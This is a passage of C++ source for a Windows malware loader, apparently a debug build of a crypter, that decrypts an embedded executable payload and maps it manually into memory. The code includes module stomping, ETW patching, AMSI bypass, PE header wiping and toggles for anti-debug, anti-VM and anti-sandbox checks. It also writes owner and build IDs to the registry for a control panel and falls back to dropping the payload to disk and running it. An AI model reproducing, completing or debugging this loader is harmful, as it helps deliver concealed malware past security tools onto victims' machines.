    if (file[0] != 'M' || file[1] != 'Z') { MapNote(mr, "no MZ signature"); return false; }

    IMAGE_DOS_HEADER* dos = (IMAGE_DOS_HEADER*)file.data();
    if (dos->e_lfanew <= 0 || (size_t)dos->e_lfanew + sizeof(IMAGE_NT_HEADERS64) > file.size()) {
        MapNote(mr, "bad e_lfanew 0x%lX", (unsigned long)dos->e_lfanew);
        return false;
    }
    IMAGE_NT_HEADERS64* nt = (IMAGE_NT_HEADERS64*)(file.data() + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) { MapNote(mr, "no PE signature"); return false; }
    if (nt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) {
        MapNote(mr, "not PE32+ (magic 0x%X)", (unsigned)nt->OptionalHeader.Magic);
        return false;
    }

    const DWORD sizeOfImage = nt->OptionalHeader.SizeOfImage;
    const DWORD sizeOfHeaders = nt->OptionalHeader.SizeOfHeaders;
    const uint64_t preferred = nt->OptionalHeader.ImageBase;
    const DWORD entryRva = nt->OptionalHeader.AddressOfEntryPoint;
    const int nsec = nt->FileHeader.NumberOfSections;
    IMAGE_SECTION_HEADER* sec = IMAGE_FIRST_SECTION(nt);

    if (sizeOfImage < 0x1000 || sizeOfImage > 0x20000000) { MapNote(mr, "insane SizeOfImage 0x%lX", (unsigned long)sizeOfImage); return false; }
    if (entryRva == 0 || entryRva >= sizeOfImage) { MapNote(mr, "bad entry RVA 0x%lX", (unsigned long)entryRva); return false; }
    if (sizeOfHeaders > file.size()) { MapNote(mr, "SizeOfHeaders 0x%lX larger than file", (unsigned long)sizeOfHeaders); return false; }

    for (int i = 0; i < nsec; i++) {
        if (sec[i].SizeOfRawData == 0) continue;
        if ((size_t)sec[i].VirtualAddress + sec[i].SizeOfRawData > sizeOfImage ||
            (size_t)sec[i].PointerToRawData + sec[i].SizeOfRawData > file.size()) {
            MapNote(mr, "section %d out of bounds (va 0x%lX raw 0x%lX size 0x%lX)", i,
                    (unsigned long)sec[i].VirtualAddress, (unsigned long)sec[i].PointerToRawData,
                    (unsigned long)sec[i].SizeOfRawData);
            return false;
        }
    }

    mr->entryRva = entryRva;      // cached before any header scrub
    mr->preferred = preferred;
    mr->sections = nsec;

    Trace("[trace] map: image=0x%lX entry=0x%lX sections=%d file=%lu",
          (unsigned long)sizeOfImage, (unsigned long)entryRva, nsec, (unsigned long)file.size());

    // ---- base selection ---------------------------------------------------
    uint8_t* base = NULL;
    bool stomped = false;

    if (kUseModuleStomp) {
        StompHost host;
        if (FindStompHost(sizeOfImage, &host)) {
            base = host.addr;
            stomped = true;
            mr->path = "stomp";
            DWORD old = 0;
            if (!VirtualProtect(base, sizeOfImage, PAGE_EXECUTE_READWRITE, &old)) {
                MapNote(mr, "stomp host not writable");
                base = NULL;
                stomped = false;
                mr->path = "private";
            }
        }
    }

    if (!base) {
        if (kUsePreferredBase) {
            base = (uint8_t*)VirtualAlloc((LPVOID)(uintptr_t)preferred, sizeOfImage,
                                          MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE);
            if (base && (uint64_t)(uintptr_t)base != preferred) {
                VirtualFree(base, 0, MEM_RELEASE);
                base = NULL;
            }
        }
        if (base) {
            Trace("[trace] map: preferred base 0x%p honoured", (void*)base);
        } else {
            base = (uint8_t*)VirtualAlloc(NULL, sizeOfImage, MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE);
            if (base) Trace("[trace] map: random base 0x%p", (void*)base);
        }
    }
    if (!base) { MapNote(mr, "no usable base (VirtualAlloc %lu)", (unsigned long)GetLastError()); return false; }

    mr->base = base;
    mr->delta = (uint64_t)(uintptr_t)base - preferred;
    Trace("[trace] map: path=%s base=0x%p delta=0x%llX", mr->path, (void*)base,
          (unsigned long long)mr->delta);

    // ---- copy image -------------------------------------------------------
    // A stomped image keeps the host DLL's PE headers: that is the whole point.
    if (!stomped) RawCopy(base, file.data(), sizeOfHeaders);

    for (int i = 0; i < nsec; i++) {
        if (sec[i].SizeOfRawData == 0) continue;
        RawCopy(base + sec[i].VirtualAddress, file.data() + sec[i].PointerToRawData,
                sec[i].SizeOfRawData);
    }
    Trace("[trace] map: %d sections copied", nsec);

    // ---- base relocations -------------------------------------------------
    const IMAGE_DATA_DIRECTORY* dirs = nt->OptionalHeader.DataDirectory;
    DWORD relocRva = dirs[IMAGE_DIRECTORY_ENTRY_BASERELOC].VirtualAddress;
    DWORD relocSize = dirs[IMAGE_DIRECTORY_ENTRY_BASERELOC].Size;

    if (mr->delta != 0) {
        if (!relocRva || !relocSize) {
            MapNote(mr, "off-base load with no relocation table");
            if (!stomped) VirtualFree(base, 0, MEM_RELEASE);
            mr->base = NULL;
            return false;
        }
        DWORD done = 0, off = 0;
        while (off + sizeof(IMAGE_BASE_RELOCATION) <= relocSize) {
            IMAGE_BASE_RELOCATION* blk = (IMAGE_BASE_RELOCATION*)(base + relocRva + off);
            if (blk->SizeOfBlock < sizeof(IMAGE_BASE_RELOCATION)) break;
            const DWORD count = (blk->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / sizeof(WORD);
            WORD* entries = (WORD*)((uint8_t*)blk + sizeof(IMAGE_BASE_RELOCATION));
            for (DWORD k = 0; k < count; k++) {
                const int type = entries[k] >> 12;
                const DWORD rva = blk->VirtualAddress + (entries[k] & 0x0FFF);
                if (type == 0) continue;                       // padding
                if (rva + 8 > sizeOfImage) continue;
                if (type == IMAGE_REL_BASED_DIR64) {
                    uint64_t* p = (uint64_t*)(base + rva);
                    *p += mr->delta;
                    done++;
                } else if (type == IMAGE_REL_BASED_HIGHLOW) {
                    uint32_t* p = (uint32_t*)(base + rva);
                    *p += (uint32_t)mr->delta;
                    done++;
                }
            }
            off += blk->SizeOfBlock;
        }
        mr->relocs = (int)done;
        Trace("[trace] map: %lu relocations applied", (unsigned long)done);
        if (!done) {
            MapNote(mr, "relocation table produced zero fixups");
            if (!stomped) VirtualFree(base, 0, MEM_RELEASE);
            mr->base = NULL;
            return false;
        }
    } else {
        Trace("[trace] map: base matches imagebase, relocations untouched");
    }

    // ---- imports ----------------------------------------------------------
    DWORD impRva = dirs[IMAGE_DIRECTORY_ENTRY_IMPORT].VirtualAddress;
    if (!impRva) {
        MapNote(mr, "no import directory");
        if (!stomped) VirtualFree(base, 0, MEM_RELEASE);
        mr->base = NULL;
        return false;
    }

    int resolved = 0, modules = 0;
    IMAGE_IMPORT_DESCRIPTOR* imp = (IMAGE_IMPORT_DESCRIPTOR*)(base + impRva);
    for (; imp->Name != 0; imp++) {
        const char* dllName = (const char*)(base + imp->Name);
        HMODULE hMod = LoadLibraryA(dllName ? dllName : "");
        if (!hMod) {
            MapNote(mr, "LoadLibraryA failed for '%s' (%lu)", dllName ? dllName : "?", (unsigned long)GetLastError());
            if (!stomped) VirtualFree(base, 0, MEM_RELEASE);
            mr->base = NULL;
            return false;
        }
        modules++;

        IMAGE_THUNK_DATA64* thunk = (IMAGE_THUNK_DATA64*)(base + (imp->OriginalFirstThunk ? imp->OriginalFirstThunk : imp->FirstThunk));
        IMAGE_THUNK_DATA64* iat = (IMAGE_THUNK_DATA64*)(base + imp->FirstThunk);
        for (; thunk->u1.AddressOfData; thunk++, iat++) {
            FARPROC fn = NULL;
            if (thunk->u1.Ordinal & IMAGE_ORDINAL_FLAG64) {
                fn = GetProcAddress(hMod, (LPCSTR)(thunk->u1.Ordinal & 0xFFFF));
            } else {
                IMAGE_IMPORT_BY_NAME* ibn = (IMAGE_IMPORT_BY_NAME*)(base + (DWORD)thunk->u1.AddressOfData);
                fn = GetProcAddress(hMod, (LPCSTR)ibn->Name);
            }
            if (!fn) {
                MapNote(mr, "GetProcAddress failed in '%s'", dllName ? dllName : "?");
                if (!stomped) VirtualFree(base, 0, MEM_RELEASE);
                mr->base = NULL;
                return false;
            }
            iat->u1.Function = (uint64_t)(uintptr_t)fn;
            resolved++;
        }
    }
    mr->imports = resolved;
    mr->modules = modules;
    Trace("[trace] map: %d imports resolved across %d modules", resolved, modules);

    // ---- static TLS -------------------------------------------------------
    DWORD tlsRva = dirs[IMAGE_DIRECTORY_ENTRY_TLS].VirtualAddress;
    if (tlsRva) {
        IMAGE_TLS_DIRECTORY64* tls = (IMAGE_TLS_DIRECTORY64*)(base + tlsRva);
        const ULONGLONG rawBegin = tls->StartAddressOfRawData;
        const ULONGLONG rawEnd = tls->EndAddressOfRawData;
        const SIZE_T rawSize = (SIZE_T)(rawEnd - rawBegin);
        const SIZE_T total = rawSize + (SIZE_T)tls->SizeOfZeroFill;

        if (total > 0) {
            SIZE_T allocSize = total + sizeof(void*);
            void* tlsBlock = VirtualAlloc(NULL, allocSize, MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE);
            if (tlsBlock) {
                if (rawSize && rawBegin >= (ULONGLONG)(uintptr_t)base &&
                    rawEnd <= (ULONGLONG)(uintptr_t)base + sizeOfImage) {
                    RawCopy(tlsBlock, (const void*)(uintptr_t)rawBegin, rawSize);
                }
                DWORD slot = TlsAlloc();
                if (slot != TLS_OUT_OF_INDEXES) {
                    if (tls->AddressOfIndex) *(DWORD*)(uintptr_t)tls->AddressOfIndex = slot;
                    TlsSetValue(slot, tlsBlock);
                    // TEB->ThreadLocalStoragePointer sits at 0x58 on x64
                    void*** tebTls = (void***)((uint8_t*)NtCurrentTeb() + 0x58);
                    if (*tebTls) (*tebTls)[slot] = tlsBlock;
                    Trace("[trace] map: static TLS slot %lu block %lu bytes",
                          (unsigned long)slot, (unsigned long)allocSize);
                }
            }
        }

        if (tls->AddressOfCallBacks) {
            PIMAGE_TLS_CALLBACK* cb = (PIMAGE_TLS_CALLBACK*)(uintptr_t)tls->AddressOfCallBacks;
            for (int i = 0; cb && cb[i] && i < 64; i++) {
                LONG cbCode = 0;
                g_tlsCb = cb[i];
                g_tlsBase = base;
                if (GuardedRun(TlsThunk, NULL, &cbCode)) {
                    mr->tlsCallbacks++;
                } else {
                    Trace("[trace] map: TLS callback %d faulted 0x%08lX", i, (unsigned long)cbCode);
                }
                g_tlsCb = NULL;
            }
            Trace("[trace] map: %d TLS callbacks run", mr->tlsCallbacks);
        }
    }

    // ---- exception directory ---------------------------------------------
    DWORD pdataRva = dirs[IMAGE_DIRECTORY_ENTRY_EXCEPTION].VirtualAddress;
    DWORD pdataSize = dirs[IMAGE_DIRECTORY_ENTRY_EXCEPTION].Size;
    if (pdataRva && pdataSize) {
        const DWORD count = pdataSize / sizeof(RUNTIME_FUNCTION);
        if (RtlAddFunctionTable((PRUNTIME_FUNCTION)(base + pdataRva), count, (DWORD64)(uintptr_t)base)) {
            Trace("[trace] map: %lu exception entries registered", (unsigned long)count);
        } else {
            Trace("[trace] map: RtlAddFunctionTable refused %lu entries", (unsigned long)count);
        }
    }

    if (!stomped) RegisterModuleInPeb(base, sizeOfImage, entryRva);

    // ---- page protections -------------------------------------------------
    for (int i = 0; i < nsec; i++) {
        const DWORD va = sec[i].VirtualAddress;
        const DWORD vsize = sec[i].Misc.VirtualSize ? sec[i].Misc.VirtualSize : sec[i].SizeOfRawData;
        if (!vsize) continue;
        const DWORD ch = sec[i].Characteristics;
        DWORD prot = PAGE_READONLY;
        if (ch & IMAGE_SCN_MEM_EXECUTE) prot = (ch & IMAGE_SCN_MEM_WRITE) ? PAGE_EXECUTE_READWRITE : PAGE_EXECUTE_READ;
        else if (ch & IMAGE_SCN_MEM_WRITE) prot = PAGE_READWRITE;

        DWORD old = 0;
        VirtualProtect(base + va, vsize, prot, &old);
    }
    FlushInstructionCache(GetCurrentProcess(), base, sizeOfImage);

    if (!stomped) ScrubMappedHeaders(base, sizeOfHeaders);
    Trace("[trace] map: entry kept at 0x%llX",
          (unsigned long long)((uintptr_t)base + mr->entryRva));

    mr->ok = true;
    Trace("[trace] map: complete path=%s ok=%d", mr->path, (int)mr->ok);
    return true;
}

// ---------------------------------------------------------------------------
// watchdog: samples the thread that called the payload entry and names the
// module it is parked in. A silent stall then has a location instead of a guess.
static const int kWatchdogSeconds = 60;

static DWORD WINAPI StallWatchdog(LPVOID param) {
    DWORD mainThreadId = (DWORD)(uintptr_t)param;
    HANDLE hMain = OpenThread(THREAD_SUSPEND_RESUME | THREAD_GET_CONTEXT | THREAD_QUERY_INFORMATION,
                              FALSE, mainThreadId);
    if (!hMain) { Trace("[trace] watchdog: OpenThread failed %lu", (unsigned long)GetLastError()); return 0; }

    for (int i = 0; i < kWatchdogSeconds / 2; i++) {
        Sleep(2000);

        DWORD prev = SuspendThread(hMain);
        if (prev == (DWORD)-1) break;

        CONTEXT ctx;
        ZeroMemory(&ctx, sizeof(ctx));
        ctx.ContextFlags = CONTEXT_CONTROL;
        uint64_t rip = 0;
        if (GetThreadContext(hMain, &ctx)) rip = (uint64_t)ctx.Rip;

        ResumeThread(hMain);

        if (!rip) continue;

        PVOID modBase = NULL;
        wchar_t modPath[MAX_PATH];
        ZeroMemory(modPath, sizeof(modPath));
        const char* where = "unmapped";
        if (RtlPcToFileHeader((PVOID)(uintptr_t)rip, &modBase) && modBase) {
            DWORD n = GetModuleFileNameW((HMODULE)modBase, modPath, MAX_PATH);
            if (n > 0) {
                const wchar_t* leaf = modPath;
                for (DWORD k = 0; k < n; k++) if (modPath[k] == L'\\') leaf = modPath + k + 1;
                Trace("[trace] watchdog: +%ds main thread 0x%llX in %ls+0x%llX  (wininet=%d winhttp=%d)",
                      (i + 1) * 2, (unsigned long long)rip, leaf,
                      (unsigned long long)(rip - (uint64_t)(uintptr_t)modBase),
                      GetModuleHandleW(L"wininet.dll") ? 1 : 0,
                      GetModuleHandleW(L"winhttp.dll") ? 1 : 0);
                continue;
            }
        }
        Trace("[trace] watchdog: +%ds main thread 0x%llX %s", (i + 1) * 2,
              (unsigned long long)rip, where);
    }

    CloseHandle(hMain);
    Trace("[trace] watchdog: stopped");
    return 0;
}

// ---------------------------------------------------------------------------
static bool CallMappedEntry(void* entryAddr, uint8_t* base) {
    LONG code = 0;
    g_entryFn = entryAddr;
    g_entryBase = base;
    bool ok = GuardedRun(EntryThunk, NULL, &code);
    g_entryFn = NULL;
    g_entryBase = NULL;
    if (ok) Trace("[trace] entry returned");
    else Trace("[trace] entry faulted 0x%08lX", (unsigned long)code);
    return ok;
}

int main(int argc, char* argv[]) {
    Trace("===== run start =====");
    Trace("[trace] main() entered (in-memory build)");
    Trace("[trace] log: %ls", LogPath().c_str());
    (void)argc; (void)argv;

    OpenDebugConsole();

    printf("=== DEBUG LOADER - IN-MEMORY MAP ===\n\n");
    printf("[DEBUG] environment gates and header wipe are logged, not enforced\n\n");

    std::string auth = DecryptString(ES.AUTHENTICATION);
    std::string BuildID = DecryptString(ES.BUILD_ID);
    std::string keyPath = DecryptString(ES.REGISTRY_KEY_PATH);
    Trace("[trace] auth='%s' build='%s' keylen=%u", auth.c_str(), BuildID.c_str(), (unsigned)keyPath.size());
    printf("owner id : %s\nbuild id : %s\nregistry : HKCU\\%s\n", auth.c_str(), BuildID.c_str(), keyPath.c_str());

    printf("payload  : %lu bytes (%s)\n", (unsigned long)embedded_exe_data.size(),
           (embedded_exe_data.size() > 2 && embedded_exe_data[0] == 0x4D && embedded_exe_data[1] == 0x5A) ? "MZ" : "not MZ");
    printf("toggles  : anti_debug=%d anti_vm=%d anti_sandbox=%d amsi=%d etw=%d\n\n",
           (int)enable_anti_debug, (int)enable_anti_vm, (int)enable_anti_sandbox,
           (int)enable_bypass_amsi, (int)enable_patch_etw);

    {
        char boxText[512];
        snprintf(boxText, sizeof(boxText) - 1, "probe-v4 | manual map\n\npayload: %lu bytes\nlog: %ls\n\nPress OK to continue.",
                 (unsigned long)embedded_exe_data.size(), LogPath().c_str());
        Box("DEBUG LOADER - START", boxText);
    }

    if (embedded_exe_data.empty()) {
        Trace("[trace] ERROR payload vector empty");
        printf("[DEBUG] payload vector is EMPTY - injection step failed\n");
        Sleep(15000);
        return 1;
    }

    // registry values the panel reads back
    bool aok = WriteAuthToRegistry(auth);
    bool bok = WriteBuildIDToRegistry(BuildID);
    Trace("[trace] registry write auth=%d build=%d", (int)aok, (int)bok);
    printf("registry : auth=%s build=%s\n\n", aok ? "OK" : "FAIL", bok ? "OK" : "FAIL");

    PatchETW();
    BypassAMSI();
    wipe_pe_header();

    std::string key = DecryptString(ES.DECRYPTION_KEY);
    std::vector<uint8_t> plain = DecryptExeData(embedded_exe_data, key);
    Trace("[trace] payload decrypted in memory: %lu bytes", (unsigned long)plain.size());

    SleepObfuscated(300);

    MapResult mr;
    bool mapped = MapPayload(plain, &mr);

    bool launched = false;
    if (mapped) {
        printf("map      : OK base=0x%p entry=+0x%lX imports=%d modules=%d relocs=%d tls=%d\n",
               (void*)mr.base, (unsigned long)mr.entryRva, mr.imports, mr.modules, mr.relocs, mr.tlsCallbacks);
        Trace("[trace] map OK - calling entry");

        // sample the calling thread while the payload runs, so a stall has a home
        HANDLE hWatch = CreateThread(NULL, 0, StallWatchdog, (LPVOID)(uintptr_t)GetCurrentThreadId(), 0, NULL);
        CallMappedEntry(mr.base + mr.entryRva, mr.base);
        if (hWatch) CloseHandle(hWatch);
        launched = true;
    } else {
        printf("map      : FAILED (%s)\n", mr.reason);
        Trace("[trace] map failed, falling back to disk drop");
        launched = DropAndRun(plain, true);
    }

    if (!plain.empty()) ZeroMemory(plain.data(), plain.size());
    Trace("[trace] plaintext buffer zeroed");

    Trace("[trace] result: map=%d launched=%d", (int)mapped, (int)launched);

    {
        char boxText[512];
        snprintf(boxText, sizeof(boxText) - 1,
                 "in-memory: %s\n%s\nlaunched: %s\n\nlog: %ls",
                 mapped ? "OK" : "FAILED",
                 mapped ? "" : mr.reason,
                 launched ? "yes" : "no",
                 LogPath().c_str());
        Box("DEBUG LOADER - RESULT", boxText);
    }

    Trace("[trace] done - holding window");
    HANDLE hIn = GetStdHandle(STD_INPUT_HANDLE);
    DWORD cmode = 0;
    if (hIn != INVALID_HANDLE_VALUE && hIn != NULL && GetConsoleMode(hIn, &cmode)) {
        printf("\nPress Enter to exit (auto-close in 20s)...\n");
        WaitForSingleObject(hIn, 20000);
    } else {
        Sleep(20000);
    }

    FreeConsole();
    return launched ? 0 : 1;
}
